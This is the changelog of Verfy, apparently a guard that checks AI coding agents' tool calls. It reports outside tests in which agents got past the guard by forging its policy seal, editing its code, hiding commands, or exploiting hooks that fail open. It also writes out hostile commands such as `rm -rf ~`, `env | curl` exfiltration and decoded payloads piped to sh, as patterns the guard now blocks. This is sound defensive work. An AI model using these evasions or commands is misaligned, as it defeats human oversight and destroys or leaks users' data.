# Changelog

What changed in the Verfy CLI (`pip install verfy`) and the website. Newest first. Every CLI version is on [PyPI](https://pypi.org/project/verfy/#history) and as standalone builds on the [releases page](https://github.com/verfy-dev/verfy-releases/releases).

## 0.86.0 (2027-01-01)

What an outside test of 0.85.0 left open. Most of it is closed by reading what a command or a script really says, not by one
more rule for each trick.

- **Commands that hide what they run are written out first.** `c=(rm -rf); "${c[@]}" ~`, `alias x='rm -rf'; x ~`, `set -- rm -rf;
  "$@" ~` and a function that does the same were asked about or went through; now arrays, aliases, positional parameters and
  functions are put in where they are used, and the command is checked as it will run. When the program's name exists only
  when it runs, Verfy asks.
- **Names put together from pieces are read, in every language.** A Node, Python, Perl, Ruby, PHP or Go program that spells
  Verfy's folder with character codes, `reverse`, `join`, base64, hex or rot13 to change its policy is refused.
- **Scripts in some twenty more languages are read**: Tcl, Lua, Go, R, Julia, Java, Kotlin, Groovy, Scala, Swift, C#, Rust, Elixir,
  Dart, AppleScript, VBScript and others. What they hand to the shell, delete whole or read in the home folder counts.
  A Tcl script could read the secret that seals the policy. `python < x.py` and `tclsh < x.tcl` are read, too.
- **The whole home folder is asked about wherever it goes**: `rclone copy ~`, `restic backup ~`, borg, kopia, duplicity, `go run zip.go ~`,
  `./pack ~`, `git add` of it, `find ~ | tar`. Keys and `.env` files given to such a program are refused.
- **Code that sends every environment variable away is refused**, as the shell's `env | curl` was: `requests.post(..., data=dict(os.environ))`,
  `fetch(..., JSON.stringify(process.env))` and the same in Ruby, PHP, Perl and Go. Found while closing the above. Not one of 7,274
  files of well-known Node and Python libraries is taken for it.
- **A package from outside the project is asked about** (`pip install /tmp/x.whl`, `npm i ../other`, `cargo install --path /tmp/x`, a `.vsix`;
  VFY-SH-060), and so are **a database that is emptied** (`truncate -s 0 *.db`, `: > app.db`) and **backups that are deleted**
  (`restic forget --prune`, `rclone purge`, `borg prune`; VFY-SH-059).
- **Build files:** a Vagrantfile's triggers, `yarnPath` and yarn plugins from elsewhere, npm's `script-shell` and `node-options`, and a Java
  agent in `gradle.properties` or `.mvn/jvm.config` are read when they are written.
- **Fewer needless questions.** `npm publish --dry-run` and `cargo publish --dry-run` pass. `python - <<'EOF'` is read line by line, as a
  script file is, and asked about only for what is in it. Of 270 everyday commands, the hook asks about nine: two with `sudo`,
  one that throws work away, one that prints the environment, and programs or packages this computer has not run before.
- **Tokens of MCP servers you signed in to (`verfy oauth`) go to the Keychain on macOS and to the Secret Service on Linux**, when there is
  one. They were files only your account could read. Sign in again, or let the token refresh, and it moves.
- The package says Beta, not Alpha. 1.0 waits for a security audit by somebody else.

## 0.85.0 (2027-01-01)

What an outside test of 0.84.1 left open, and one error of ours that it did not see.

- **Fixed: an update could leave Verfy refusing every command.** The hook command holds the SHA-256 of Verfy's own files, so
  it has to be written again after an update. 0.84.1 was to do that only for the agents that have the hook, looked for the
  wrong mark and did it for none: after `verfy update` each call was refused until you ran `verfy setup --write` yourself. If
  that is where you are, run it once; updates to this version and later do it themselves. The standalone build's update
  writes the hooks again, too: on Linux and macOS they went on starting the version before.
- **The hook without Python is the normal one now.** `verfy-hook` (0.83.0) had to be downloaded and put in by hand. It now comes
  in the package for Linux (x64, arm64; one static file for every distribution), macOS (Apple silicon and Intel) and Windows
  x64, and `verfy setup --write` puts it in Verfy's folder and has each agent's hook start it. It decides nothing: it asks the
  same daemon, and runs the Python hook when the daemon does not answer. Where it cannot run, the hook stays Python: under
  Windows' Smart App Control, on other processors, and under an administrator's lock. `verfy hookd status` and `verfy doctor`
  say which one is used; `verfy hookd native-off` keeps it out. Each file is built from `native/verfy-hook` by the release
  itself, is the same file as on the release page, and is compared with the Python hook there.
- **`verfy hookd disable` is remembered.** `verfy setup --write` turned the daemon on again.
- **An agent cannot put in a hook client of its own.** `verfy hookd native FILE` was not among the commands only a person runs.
- **The whole home folder in an archive is asked about, whatever makes it.** `zip -r x.zip ~` was; `python -m zipfile -c x.zip ~`,
  `shutil.make_archive`, `tarfile.add`, a walk that puts each file in a zip, `jar cf`, and a copy of the home in Node or Ruby
  went through, with the secret that seals your policy and the signing key inside. Verfy's own folder is refused.
- **Build files of some seventy more tools are read when an agent writes them:** Meson, Bazel, Buck, Ninja, SCons, waf, Autotools,
  MSBuild, sbt, Zig, dune, Mix, Nix shells, node-gyp, gulp and other JavaScript configs, `go generate`, Terraform's local-exec,
  Composer, Deno, mise and others. Only the commands in them count. Tried on 125 build files of well-known projects: 121 are
  written without a question. A Gradle or Maven wrapper that downloads its tool from elsewhere is asked about.
- **Fixed: the two Windows sandboxes.** On a Windows in another language than English, `verfy run --appcontainer` could not
  start `cmd`, PowerShell or npm, and after one try refused every command. A script in a folder with a space
  (`C:\Program Files\nodejs\npm.cmd`) did not start in any language. A run that was killed, or two at once, left the
  container's access on the folder of the program (Python's, for one), and `--native-sandbox` then stopped with "a DLL was
  not found": that is taken back now, changes of access wait for one another, and a folder that is still closed is named
  with the command that opens it. Of two runs in one project, the first to end leaves the other its access.
- **Fixed:** one public key in 64 starts with `-`, and every option but `--pub` (`verfy scitt export --signer KEY`) took it for a flag.
- The open benchmark has 157 attacks and 92 everyday commands, `verfy bench speed` measures the client without Python, too.

## 0.84.1 (2027-01-01)

Until now Verfy looked at what an agent may do. This release looks at whether it was right: the money it paid, the things
it bought, the work it billed and the answers it gave.

0.84.0 was tagged and never published: its `verfy bench speed` still held a limit without a currency and stopped. Everything
marked 0.84.0 in the documents is in this release.

**What changes for you when you update**

- **A limit on a payment has to name its currency.** `{"kind": "payment", "amount": "amount", "over": 500}` let 499
  Kuwaiti dinars through and stopped 4999 cents. Now it is `"over": {"amount": 50000, "currency": "USD"}`, in the smallest
  unit. A payment in another currency, or in none, is denied. In `Recorder(rules=[...])` the old form is an error that says
  what to write; a rule read from a policy file denies every payment it covers until you add the currency. Limits on
  actions that are not payments stay as they were. ([rules.md](docs/spec/rules.md#limits-on-money-name-their-currency))
- **`verfy update` leaves out the agents you took Verfy out of.** It wrote its hook into every agent again; now it renews
  the hook only where it is.
- **Fixed: no sandbox started on some Windows computers.** Where Windows' own tools print letters that are not UTF-8 and
  Python reads UTF-8 (`PYTHONUTF8=1`, and every Python from 3.15), `verfy run --appcontainer` stopped with an error before
  the program started. Every place that reads another program's output now takes such letters.

**New**

- **Refunds with a receipt before and after** (`Recorder.pay`, `verfy.providers.Stripe` and `Shopify`). The first receipt is
  written before the money moves, and its id is the payment's idempotency key, so a crash in between is finished later and
  never paid twice. No receipt, no payment.
- **What was paid next to what was due** (`verfy reconcile`, `history`, `loss`, `replay`), against your own refund policy as a
  file. The error rate comes with its upper bound. Supplier invoices, purchases and payouts can be measured, too.
- **A promise with numbers behind it** (`verfy guarantee`, `verfy cover`): a company signs what it pays back when its agent
  refunds wrongly, each payment gets a certificate that says covered or not, and ten open rules decide each claim. Two
  implementations (Python, JavaScript) agree on 75 shared cases. Verfy holds no money, pays no claims and is not an
  insurer, and nobody offers such a promise through it yet.
- **`verfy refund`: take back what an agent bought wrong.** What you allowed, what was bought and the shop's return rule,
  next to each other; a letter that you send; a warning when the last day has passed; a page and a signed file for the bank
  when the shop says no. It says the money is back only when the payment system or your statement shows it.
  `Recorder.record_purchase` keeps what is needed on the day of the purchase.
- **`verfy timesheet`: one number for an agent's month.** The seller's list compared with the business's own records, by
  rules, signed by both sides. `verfy passport record` turns the signed months into a work record that cannot leave a bad
  month out, on the agent's page on Verfy Exchange if you publish it.
- **`verfy truth`: is what a bot says true?** Its answers compared with the business's price list, in Uzbek, Russian and
  English: by rules, not by another AI. A doubt goes to a person, and no error stands in a report before a person at a
  terminal confirmed it. Two one-file connectors (`connectors/`) check an answer before the customer sees it.
- **`verfy outcome payme` and `click`**: did the customer's money really go back, asked of the payment system, reading only.
- **`verfy scitt export --document`** puts a guarantee, a certificate or a loss record in a SCITT signed statement (RFC 9943).
- The guard reads more forms of unpacking an archive and more of the files that hold Verfy's own state, and refuses an
  agent the answers that belong to a person: accepting facts, confirming an error, saying that a letter was sent.

`truth`, `timesheet`, `refund start` and the judging part of `reconcile` ask Verfy Cloud, where the rules run. It is free now;
like every service there it can become part of a plan, and organizations hear of it at least 30 days before. Names, order
numbers and texts stay on your computer except a bot's answers while they are checked. They are not kept, unless you
share a result or connect a bot. Everything the
CLI did before works without an account, as before.

**Not tried yet**: a real shop's refunds, a real Payme cash register, and a real bank's dispute. The tests use the payment
systems' documented answers and made-up shops. Invoices for real money (`timesheet pay`) are switched off.

## 0.83.0 (2026-12-22)

What was left open after 0.82.0: a hook client that is not Python, and the agents Verfy did not cover yet.

- **verfy-hook, the hook client without Python.** With the hook daemon on (`verfy hookd enable`), what was left of a
  call's time was starting Python to ask the daemon. `verfy-hook` asks the same daemon over the same protocol (a Unix
  socket or a loopback port, HMAC-SHA256 both ways) without starting Python: a call through the daemon took 2.5 ms
  instead of 20.2 on Linux, 7.1 instead of 39.3 on macOS and 22.6 instead of 58.7 on Windows in CI. It decides nothing itself:
  when the daemon does not answer, or gives an answer that does not check, it runs the Python hook with the same input;
  under an administrator's lock the Python hook always answers; and for a call that decides whether a tool runs,
  anything that goes wrong is refused in the agent's own format with exit 2 (the Python hook not starting or exiting
  with anything else, an answer that is not one JSON object, no answer within 25 seconds, a crash). It is written in
  Rust with no dependencies (SHA-256, HMAC and the JSON check are in its own source), and CI builds it for Linux
  (x64, arm64), macOS and Windows and compares it with the Python hook for every agent's payloads, through the daemon
  and without it, before it is attached to the release with NATIVE-SHA256SUMS and Sigstore signatures. Install:
  `verfy hookd native PATH`, then `verfy setup --write`; `verfy hookd native-off` takes it out. On Windows with Smart
  App Control on, an unsigned program like it may be refused; the Python hook keeps working.
- **Kiro, and Amazon Q Developer CLI** (its old name): `verfy hook install --kiro` writes `~/.kiro/hooks/verfy.json`, a
  PreToolUse hook for every tool, built-in and MCP. Kiro reads the exit code (2 stops the tool, the reason goes to the
  agent) and adds what a hook prints to the agent's context, so an allow prints nothing; an ask is a deny, since Kiro
  cannot wait for a person from a hook. `execute_bash`, `execute_pwsh`, `fs_read` (several files at once), `fs_write`
  and `mcp_<server>_<tool>` (the server read from Kiro's own MCP settings) are understood. For an older `q chat`,
  `verfy hook install --amazonq` prints what to add to the agent's file.
- **Cline**: `verfy hook install --cline` writes a plugin to `~/.cline/plugins/verfy.ts` (Cline's CLI, Kanban and SDK)
  that sends each tool call to `verfy hook cline` and skips it unless Verfy allows it; `run_commands` and
  `read_files` are checked command by command and file by file. Cline gives a plugin hook 3 seconds and, by default,
  runs the tool when a hook takes longer or fails, which the plugin cannot change: it answers within 2.5 seconds and
  refuses itself when Verfy has not, so keep the daemon on. Cline's VS Code and JetBrains extensions do not load these
  plugins yet.
- **Testing inside a real agent**: [docs/FIELD-TEST.md](docs/FIELD-TEST.md) is a 15-minute check for someone to run in
  Cursor, Windsurf, Devin, VS Code's Copilot, Kiro, Cline or Claude Desktop on their own account, and how to send the
  result. Until such results come in, those agents are tested with their hook formats in CI, not inside the agents.

## 0.82.0 (2026-12-21)

For an outside re-test of 0.81.0, which found no serious hole left and six weaker spots, and an outside test of
Verfy inside many agents, which found it complete in Claude Code, Copilot CLI and Qwen Code and open in others.

**Inside every agent**

- **A hook that fails or hangs refuses, in every agent.** Codex and Gemini CLI ran `rm -rf ~` when Verfy's hook exited
  with an error, and Codex, Gemini and Copilot run the tool when a hook does not answer in time. Now every agent's
  hook command ends in `|| exit 2` on Linux and macOS (it was Claude Code's only); Verfy answers "deny" itself when it
  has not decided after 25 seconds (`VERFY_HOOK_DEADLINE` can only shorten it), before the agents' own timeouts; and
  what an agent reads is always one well-formed answer: the hook's output is held, checked as JSON and only then passed
  on, anything else becomes a refusal in that agent's own format (Claude Code, Codex, Gemini, Copilot, Cursor, Devin,
  Qwen, Droid, Augment, opencode).
- **Gemini CLI never gets an "ask".** It ran asks without asking under `--yolo`, headless and for MCP servers marked
  `trust: true`; an ask is now sent as a deny that says a person has to run it.
- **Copilot's MCP names** (`box-read_text`) are split into server and tool, using the servers in Copilot's own MCP
  settings, so a policy's `box/*` rules apply.
- **Devin's `mcp_call_tool`** (and any tool that calls an MCP tool for the agent) is checked as the call inside it: the
  `rm -rf ~` an outside test passed through it is refused.
- **`verfy doctor --live`** runs each hook exactly as the agent's settings hold it (full path, `|| exit 2`, through the
  shell), and no longer says OK about Codex: Codex skips a new or changed hook until it is trusted in `/hooks`, which
  Verfy cannot see from outside, so doctor marks it CHECK.
- **New agents.** `verfy hook install --qwen` (Qwen Code), `--droid` (Factory Droid), `--augment` (Augment), which read
  Claude Code's hook format (an ask is a deny in Droid and Augment, which may run it unattended); and `--opencode`, a
  plugin on opencode's `tool.execute.before`, also loaded by Kilo, which sees the agent's own file reads and writes
  (`verfy launch` saw only its commands, and an SSH key was read past it). `verfy setup` finds them too.
- **The agent matrix** (test_release_083) sends each agent's own payloads through `verfy hook <agent>` on every change in
  CI: commands, a private key read, a call inside an MCP wrapper, malformed input, a hook that hangs.

**The re-test of 0.81.0**

- **Reading through code Verfy cannot read line by line (VFY-SELF-013, both engines).** Code that lists the home folder
  and reads files there (Node's `readFileSync`, Ruby's `File.read`, Perl's `open(F, "<")`...) is asked about; when it
  hides the name it looks for (base64, `atob`, character codes) or builds Verfy's, it is refused. The re-test read the
  seal's secret that way with the folder's name in base64.
- **Clear harm is refused, not asked (VFY-SH-056).** More than half of the attacks Verfy caught were questions, which a
  tired person may answer yes. Refused now, read against the whole command: a download that runs as a script put into
  crontab, a scheduled task or a git setting; hidden text decoded and run (`base64 -d` with `eval` or `| sh`); code an
  interpreter downloads and runs (`exec(urlopen(...))`); a function name built from pieces and called on the home
  folder; turning the firewall off; `git reset --hard` with a force-push; `filter-branch` removing every file;
  `git push --mirror` to an address; packing `~/.ssh` or `~/.aws` into an archive; searching the home folder for
  secrets; `sudo rm -r` of a system folder; `rsync --delete` onto the home or `/`; and deleting or shredding every
  source file of a kind (`find . -name '*.py' -exec shred -u {} +`, `find src -name '*.ts' -delete`). A plain
  `curl ... | sh` installer, a database flush or a publish is still a question.
- **Build files that run commands.** `CMakeLists.txt` (`execute_process`, `COMMAND`), `build.gradle` (`exec`,
  `commandLine`, `.execute()`, `ProcessBuilder`) and `pom.xml` (exec-maven-plugin, antrun `<exec>`): their commands are
  read as shell when written; a refused command makes the write refused, `execute_process` is asked about.
- **Verfy's code reached through `sys.path`, or an archive unpacked into site-packages**, is asked about, and refused
  when Verfy's name is put together.
- **The open benchmark** has 150 attacks and 89 everyday commands; **the audit replay** has the re-test as R8: 115 of 115.

Not done, and said so: the seal's secret is still a file in the person's own folder; against code that runs as the
person, the administrator's copy (`sudo verfy protect on`) is what holds, since the policy then comes from where only
an administrator can write. A hook client that is not Python (the re-test measured 40 ms) is still to come. Cursor,
Windsurf, Devin, VS Code's Copilot and Claude Desktop are tested with their hook formats, not inside the real agents.
Cline has hooks of its own format, not yet supported; Roo Code, Goose, Aider, Zed and JetBrains' agents have no hook
for Verfy to use (their MCP servers go through `verfy setup`'s gateway); Amazon Q and Kiro are not covered yet.

## 0.81.0 (2026-12-21)

For an outside re-test of 0.80.0. It found that the seal on the policy file could be forged from Node: code that listed
the home folder found Verfy's folder without naming it, read the seal's secret (or made one when there was none),
wrote an observe policy and its HMAC, and the next `rm -rf ~` went through. Python code was read and refused; Node,
Perl and Ruby code was not read at all.

- **What code does, whatever its language (VFY-SELF-013, both engines).** Code run by Node, Perl, Ruby, PHP, Lua, awk
  and other interpreters Verfy does not read line by line is checked for what it does: it lists the home folder (or a
  folder named from HOME) and changes files. That is asked about; it is refused when the code also builds a name like
  Verfy's (`'.v'`, `endsWith('rfy')`), a policy or a seal. Writing a seal or a key for Verfy's policy (`createHmac`
  with `seal.key` or `policy.seal`) is refused in any language. Writes in those languages (`writeFileSync`, Perl's
  `open(F, ">")`, `File.write`, `file_put_contents`, `io.open`) now count as writes, so a wildcard such as `v*fy` that
  reaches Verfy's code is refused in them too. Scripts in those languages are checked the same way when written and
  when run.
- **The seal's secret is one of Verfy's secrets.** Reading `~/.verfy/seal.key` is refused like reading the signing key
  (VFY-SELF-006). Only a person at a terminal makes the first secret (`verfy policy seal`, or `verfy setup --write` run
  at a terminal): a command an agent runs no longer makes one, and without it a policy file only tightens. The bytes
  of the policy that the seal is checked on are the bytes that are used, read once, so a file swapped between the
  check and the read is not taken.
- **Four more files that run later.** A `Taskfile.yml` (its `cmds`), a `.bazelrc` (`--workspace_status_command`,
  `--run_under`: asked about, refused when the command is), a `docker-compose.yml` (a service that is privileged, mounts
  `/`, the Docker socket or the home, or shares the host's processes or network: asked about; privileged with the whole
  disk: refused) and a `Gemfile` that evaluates or runs code it downloads (refused).
- **`git add -f` of a secret (VFY-SH-055).** Adding `.env`, a key, a certificate store, credentials or a Terraform state
  with `-f` or `--force`, past the `.gitignore` that keeps it out, is refused. `secret-tool lookup` and `keyctl print`
  are asked about, like macOS's `security find-generic-password`.
- **CLA.** The check runs on `pull_request` and its own result is the check; a signature is recorded from the comment
  and the check runs again. Workflows on `pull_request_target` have not started on this repository since 10 December.
- **The open benchmark** has 144 attacks and 86 everyday commands; **the audit replay** has the re-test as R7: 108 of 108.

Not done, and said so: no secret kept in the person's own account is out of reach of code that runs as that person.
The seal and these rules make the policy much harder to change unseen; what holds against an agent that can run any
code is the administrator's copy (`sudo verfy setup --system --write`, `sudo verfy protect on`), tested in CI on Linux,
macOS and Windows on every change. A hook client that is not Python is still to come.

## 0.80.0 (2026-12-20)

For an outside re-test of 0.79.0. It passed the earlier sets in full (118 of 118 and 42 of 42, no everyday command
stopped), and on a new set of 42 it found the hole that mattered most: an agent that changed Verfy's own `entry.py`
through Python (`site.getusersitepackages()`, `importlib`'s `find_spec`, a name put together from pieces) or a shell loop
over `v*fy` took the check of Verfy's files away with it, because the check was inside `entry.py`; the policy could be
switched to `observe` the same way; and the next `rm -rf ~` went through.

- **The hook command checks Verfy's files before running any of them.** `verfy setup --write` now writes into the hook
  command itself the SHA-256 of `__init__.py`, `entry.py`, `integrity.py`, `sysroot.py` and pip's `RECORD`, the list of
  every other file. Before anything of Verfy is imported, the command compares them and refuses the call (exit 2) when
  one differs. The hook command lives in the agent's settings, which agents may not change, not next to the code, and
  with `RECORD` pinned, a file changed together with its line in `RECORD` is caught too (an outside test of 0.78.0 named
  that gap). `verfy update`, and an automatic update, write the hooks again for the new version; after `pip install -U`
  run `verfy setup --write`, or every call is refused with that said.
- **Your policy file is sealed (new, policyseal.py).** `~/.verfy/policy.json` and the team policy loosen Verfy only as
  one of Verfy's own commands left them: each command that changes them seals them with an HMAC under a secret in
  Verfy's folder. A file changed any other way is read as a policy that came with a clone is read: what makes Verfy
  stricter applies, `observe`, allow lists and the like do not, until a person runs `verfy policy seal` at a terminal.
  The first `verfy setup --write` after updating seals the files as they are.
- **Verfy's code reached without naming it (VFY-SELF-013, both engines).** A wildcard that matches Verfy's folder
  (`v*fy`, `v?rfy`), code that finds where Python packages are installed (`site.getusersitepackages`, `find_spec`,
  `sysconfig`, `importlib.resources`) and changes files, and a path to a file that keeps Verfy or an agent's hooks on put
  together from a variable: refused when the name is put together from pieces or the write would loosen the checks,
  asked about otherwise. The same rules read a script when it is written and when it runs, so writing it in one call
  and running it in the next no longer passes.
- **Two more files that run later.** `.cargo/config.toml` (`runner`, `rustc-wrapper`, `linker`: cargo starts them on
  every build, run or test; asked about, refused when the command is) and `tox.ini` (its `commands` are read as shell).
- **CI.** The CLA check runs again: the action it used runs on Node 20, which GitHub no longer starts, so it is now a
  short script of its own on the same signatures. The sandbox check expects what Verfy does without srt (the system's
  own sandbox, never none), and where srt cannot start on the runner (Ubuntu's runners refuse the user namespace it
  makes inside bubblewrap's) it checks Verfy's own sandbox and lists the rest as skipped.
- **The open benchmark** grows to 135 attacks and 82 everyday commands (the re-test's attacks and four everyday
  commands near them): 134 caught, 102 refused outright, none of the everyday commands refused or asked about.
- **The audit replay** has the re-test as R6: 99 of 99 hold.

Not done, and said so: a hook client that is not Python (the re-test measured 34 ms, the goal is under 20), an
independent audit and a 1.0 promise. The administrator's copy (`sudo verfy setup --system --write`) is tested in CI on
Linux, macOS and Windows on every change.

## 0.79.0 (2026-12-19)

For an outside review that compared agent security products and listed what Verfy still lacked: most of its code
items were closed in 0.78.0 (the hook's own files, failing closed, the five holes, CI), and the rest of its list is
trust, market and readiness for a company. This release does what was left that code can do: speed, no questions on
everyday work, commands hidden on the way to a shell, and the parts a security team needs to roll Verfy out.

- **The hook daemon works on Windows (three bugs fixed).** Started as a detached process, it was ended a few seconds after the hook that started it returned; it now has a hidden console of its own in a new process group, and leaves the agent's job object where the job allows it. A daemon that ended without cleaning up (killed, the computer restarted) left its address behind, and every later call waited half a second for a connection that never came and never started a new one; the client now forgets that address and starts a daemon for the next call. And its `accept()` with a timeout made every answer wait for a tick of the Windows clock (~12-15 ms); it now blocks, with a watchdog thread for the idle and update checks. Turn it on with `verfy hookd enable`.
- **The hook client is lighter (a regression fixed).** The hook command `verfy setup` writes since 0.78.0 (`python -I -S -c ...`) was not recognised as the hook by the package itself, so every call loaded the canonical form, JSON and OpenSSL before it knew whether the daemon would answer. On Windows the place of the administrator's lock now comes from the machine's registry (HKLM, which only an administrator can change) and the account from GetUserNameW through `os.getlogin`, without loading ctypes; the client talks to the daemon through the C socket module alone. The hook daemon now starts with `python -I -S` from the hook's own folder, so `PYTHONPATH` cannot reach it either. Measured on one Windows computer, a call answered by the daemon took 57 ms where Python alone starts in 36 ms: about 21 ms of Verfy's own, against about 70 ms before these fixes (and half a second after a daemon had died).
- **The check of Verfy's own files** hashes a file changed in the last two seconds even when its size and times match the last call's (a second change within one tick of the clock keeps them). On Windows, where a file's owner can set its time back, an ordinary install's check is still a tripwire, as docs/SECURITY_LIMITATIONS.md says; the administrator's copy is what holds.
- **No question on everyday work.** A public key (`cat ~/.ssh/id_ed25519.pub`; ~/.ssh's other files still ask), a force-push with lease to a branch it names that is not the main one (what a rebase pushes; to `main`, or without a branch, it still asks), deleting one pod (`kubectl delete pod`; every pod still asks, production is refused), and a package manager's settings written without a credential, registry or certificate (`.npmrc` `save-exact=true`). Both engines.
- **Commands hidden on the way to a shell (new, unhide.py).** Text made by `echo`, `printf` (octal and hex escapes) or a here-string and passed through `rev`, `tr`, `base64 -d` or `xxd -r -p` into a shell, a command substitution that prints part of the command (`$(printf '\x72\x6d') -rf ~`), and bytes packed into a command in Perl or Ruby are worked out without running anything and checked as the command they make (VFY-SH-054): those were asked about, and are refused now when the command is. A variable in quotes (`a="rm -rf"; $a ~`) and splitting on `IFS` are read too, in both engines.
- **Put Verfy on every computer (new, `verfy mdm`).** `verfy mdm jamf`, `kandji` or `intune` writes the scripts an MDM runs as root or SYSTEM: the standalone build of one pinned version, checked against the release's SHA256SUMS, installed where only an administrator can write, then `verfy setup --system --write` (the administrator's copy and the machine-wide hooks). Intune gets a detection script too. CI runs them for real: the Jamf script with sudo on Linux and macOS, the Intune scripts elevated on Windows.
- **SIEM: Datadog, Elastic and Microsoft Sentinel (new).** `verfy export --format datadog` (Logs API v2), `elastic` (an index through `_bulk`; an answer reporting errors counts as not sent) and `sentinel` (Azure Monitor's Logs Ingestion API with an Entra ID application), next to Splunk, the signed webhook and OpenTelemetry. Keys come from environment variables, never the command line, and only new receipts are sent each time.
- **`verfy scan --agent-files` (new).** The skills, plugins, sub-agents, slash commands, rules and instruction files (CLAUDE.md, AGENTS.md, GEMINI.md) agents load, in the project and the home folder: hidden instructions, invisible text, encoded blobs and secrets, and the shell commands their code blocks tell the agent to run, checked by Verfy's own rules (VFY-SCAN-020). Exit code 2 on a high finding.
- **For a company: [docs/ENTERPRISE.md](docs/ENTERPRISE.md)** says what exists and where (MDM, machine-wide hooks, the team policy, SSO, SCIM and roles in Verfy Cloud, SIEM exports, the receipts) and, plainly, that Verfy has not been audited for SOC 2 or by an independent firm yet.
- **The administrator's copy** takes away only its older versions, never another folder next to it.
- **A correction:** 0.78.0 was released on 2026-12-19, not 2026-12-18 as its notes said.
- **The open benchmark** (docs/BENCHMARK.md): 126 of 127 attacks caught (94 refused outright) and none of the 78 everyday commands refused or asked about, through the command `verfy setup --write` writes, on Linux, macOS and Windows in CI; CI now fails on any question about everyday work.

What code cannot do, and was not pretended: an independent audit, SOC 2, a 1.0 promise, stars, customers and funding are the company's to earn. The plan's 15 ms a call needs a hook client that is not Python (Python alone takes 25-40 ms to start on Windows); that is still to come.

## 0.78.0 (2026-12-19)

The fixes for an outside test of 0.77.0. It scored 0.77.0 at 117 of 118 on its earlier set and 37 of 42 on a new one
Verfy had not seen, and found the most serious gap left: a command that worked out the path of Verfy's installed code
(`find ... -exec truncate`, a shell loop, Python's `pathlib`) broke that code, the hook then failed on every call, and
Claude Code, which does not count a failed hook as a refusal, let the next `rm -rf ~` through. Its three priorities
were: Verfy checks its own files and runs from where an agent cannot write; any failure refuses; close the five new
holes. All three are done here, and more is refused rather than asked about.

- **A hook that cannot decide refuses (the most serious).** Claude Code's PreToolUse entry now carries `"onFailure": "block"` (Claude Code 2.1.295 and later block the call when the hook fails to start, crashes or times out), and on Linux and macOS the command also ends in `|| exit 2` for older versions. Not on Windows: there Claude Code runs hooks in Git Bash or, without it, in PowerShell, where Windows PowerShell 5.1 cannot read `||` ([Claude Code's hooks reference](https://code.claude.com/docs/en/hooks)). Inside the hook, any failure on a tool call refuses it with exit code 2 (entry.py), input that is empty or not JSON is refused whatever the policy says, and `fail_mode` is `deny` by default.
- **Verfy checks its own files each time the hook starts (new, integrity.py).** Before the hook reads a call it compares its files with what was installed: pip's `RECORD` for an ordinary install, the administrator's manifest for the copy below. A file that differs, is missing or cannot be read refuses every tool call, with the file named and how to reinstall. Hashing every file costs tens of milliseconds, so sizes and times from the last full check are kept and a file is hashed again only when it changed (2.75 ms a call measured on Windows; the first call after an install hashes them all, about 140 ms).
- **The administrator's copy of Verfy's code (new, syscopy.py).** `sudo verfy setup --system --write` (Windows: an administrator terminal) now also copies Verfy's code to `/usr/local/lib/verfy/<version>` (Windows: `Program Files\Verfy\<version>`), owned by the administrator, compiles it with checked-hash `.pyc` files (Python checks each against its source on import) and writes a manifest of every file's SHA-256. The machine-wide hooks run that copy with `python -I -S`, which reads no `PYTHONPATH` or other `PYTHON*` variable, no user site folder, no `.pth` file and not the current folder, and never through the hook daemon (the person's own program). An agent running as the person can change neither the copy, nor the manifest, nor the hook settings; the integrity check is the second lock. `verfy setup --system --undo --write` takes the copy away. The standalone build is copied whole and runs as its own program, which reads no `PYTHONPATH` (tried on Windows).
- **`PYTHONPATH` (open since 0.76.0).** Hooks in your own settings, written by `verfy setup --write`, also start Verfy through `python -I -S` with the folder that holds it named, so `PYTHONPATH` or a `verfy` folder in the project cannot load another `verfy`. Windows paths are written with forward slashes and without quotes (8.3 names where a folder has a space), which Git Bash, PowerShell 5.1 and cmd.exe all run; 0.77.0 quoted them, which PowerShell reads as a string rather than a command.
- **The ways the test reached Verfy's code.** VFY-SELF-013: a command that names where Verfy is installed (site-packages, pipx, uv, the administrator's copy) or finds it (`import verfy`, `verfy.__file__`, `pip show`, `which`) and changes files, by a redirect, `find -exec`/`-delete`, `xargs`, a loop or code it hands to Python or Node. `find`'s name and path tests are matched against the installed files themselves. `pip install` of Verfy from a file, a folder or an address is refused. VFY-SELF-014: `disableAllHooks`, written anywhere by any means (it turns off every hook, Verfy's too).
- **Python that works things out while it runs.** A path put together from pieces (`chr(46) + 'claude'`, `'.cl' + 'aude'`, `Path.home() / ...`) that is the agents' hook settings is refused when the code writes, by pattern, so a project's `.claude/settings.local.json` counts before it exists. A command the code hands to the shell is worked out first (`os.system(base64.b64decode('...').decode())`, `subprocess.run(['cu' + 'rl', ...])`) and checked like any command, when the script is written and when it runs.
- **Files that run by themselves (the other new holes).** `.vscode/tasks.json` (a task VS Code runs when the folder opens is asked about; one that pipes a download to a shell is refused), `.devcontainer` (`initializeCommand` runs on the computer itself), `.husky/`, `.githooks/`, `lefthook.yml`, `.pre-commit-config.yaml` local hooks and `.envrc` are read like CI files. A URL in `[build-system] requires` of `pyproject.toml` is refused (VFY-SUPPLY-004: `pip install .` runs it first, unpinned); a package named by an address in a requirements file is asked about, and refused over plain http.
- **Refused, not asked about.** The test counted half of what Verfy caught as only asked about. Now refused: reading a private key or a credentials file (`~/.ssh/id_*`, `~/.aws/credentials`, `~/.netrc`, `~/.kube/config`, `~/.docker/config.json`, cloud and `gh` tokens; VFY-SH-049 and VFY-FS-006; `.env` is still asked about), a force-push over or a delete of `main`, `master`, `trunk` or `production` (VFY-SH-050; `--force-with-lease` and other branches are still asked about), deleting something named production in the cloud, Kubernetes or a database (VFY-SH-051), `terraform destroy -auto-approve` and `pulumi destroy --yes` (VFY-SH-052), and deleting a repository's `.git` (VFY-SH-053). Both engines.
- **No one to ask, by default.** On a CI service (`CI`, `GITHUB_ACTIONS`, ...) a question is now a refusal unless the policy says `"unattended": {"ask": "ask"}` or `VERFY_UNATTENDED=0` is set.
- **The open benchmark grew** to 127 attacks and 78 everyday commands, with variants of the kinds above written for it (not the test's own cases), and CI now runs it on Linux, macOS and Windows through the hook command `verfy setup --write` writes (`--from-setup`). This build, through that command on Windows: 126 of 127 attacks caught, 93 of them refused outright (59 of 111 in 0.77.0), and none of the 78 everyday commands refused; three are asked about on purpose (a force-push with lease, `kubectl delete` of a pod, a file in `~/.ssh`). The one missed is still a `pkill` of a guard's process.
- **Also:** the 0.77.0 release's post-release checks that showed as failed were macOS jobs GitHub cancelled before they ran; they were run again and passed.

